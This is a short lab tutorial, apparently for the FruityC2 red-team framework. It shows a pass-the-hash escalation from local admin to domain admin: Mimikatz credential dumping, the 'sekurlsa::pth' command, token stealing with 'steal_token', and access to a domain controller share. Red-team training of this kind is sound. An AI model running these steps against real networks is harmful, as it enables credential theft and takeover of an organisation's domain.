On this tutorial, we will see how to jump from a Local admin (john) to a Domain admin (Administrator) using Pass-The-Hash (Mimikatz). Every time that credentials and hashes are dumped using inbuilt commands on FruityC2, these remains stored in the Credentials section. These Credentials will be available for all the Team members connected to FruityC2.

In this example, I’m interacting with an agent running as a Local admin (john) on WSTATION-A. We can execute a ping to the DC server just to confirm that is available. This server is the domain controller on my Lab network.

Command: `shell ping dc`
<br>

<img src="http://i.imgur.com/PpSh8tB.png" w-idth="700">
<br><br>

I tried to list the files on **\\\\DC\C$**, but this user is just a Local admin for WSTATION-A, and does not have any privileges on the network, so, It cannot list the files.

Command: `ls \\DC\C$`
<br>

<img src="http://i.imgur.com/YPVG66R.png" w-idth="700">
<br><br>

But, john is a Local admin on WSTATION-A, so we can execute **Mimikatz** to dump credentials and hashes, to then, see if there is any credentials that we can use on the network. You can see in the image that Mimikatz was successfully executed.

Command: `mimikatz`
<br>

<img src="http://i.imgur.com/kXWKH30.png" w-idth="700">
<br><br>

After dumping the credentials with Mimikatz and/or hashdump (you needs elevated privileges to run these commands), the credentials will be stored in FruityC2. If you open Credentials from the main menu, you will see all of them.

We can see in the list that we have the password/hash for a user called Administrator, for the domain THEXCOMPANY (the domain on the Lab network), yes ok, we also have the password (x.123456), but for this example we will use the hash.
<br>

<img src="http://i.imgur.com/F7tBT4F.png" w-idth="700">
<br><br>

If you click on the hash (Credentials/Password window), FruityC2 will populate “**Command >_**” input with all the values required to execute PTH using Mimikatz.

Command: `mimikatz sekurlsa::pth /user:USER /domain:DOMAIN /ntlm:HASH`
<br>

<img src="http://i.imgur.com/gxFuGZN.png" w-idth="700">
<br><br>

After the command is executed, we get the **PID** of the created process as THEXCOMPANY\Administrator, for this example, the PID is 5520.
<br>

<img src="http://i.imgur.com/pyLjIzB.png" w-idth="700">
<br><br>

Using `steal_token` and the PID obtained from the previous command, we can impersonate the user Administrator.

Command: `steal_token 5520`
<br>

<img src="http://i.imgur.com/dkvNJsg.png" w-idth="700">
<br><br>

So lets try again listing the files on **\\\\DC\C$** …

Command: `ls \\DC\C$`
<br>

<img src="http://i.imgur.com/fo3xBwy.png" w-idth="700">
<br>

**Success!** We can now interact with the DC server as Domain Admin (THEXCOMPANY\Administrator user).
<br><br>

Use `revtoself` command to reverse token privileges to the original state (user john).

Command: `revtoself`
<br>

<img src="http://i.imgur.com/2ulErga.png" w-idth="700">
<br><br>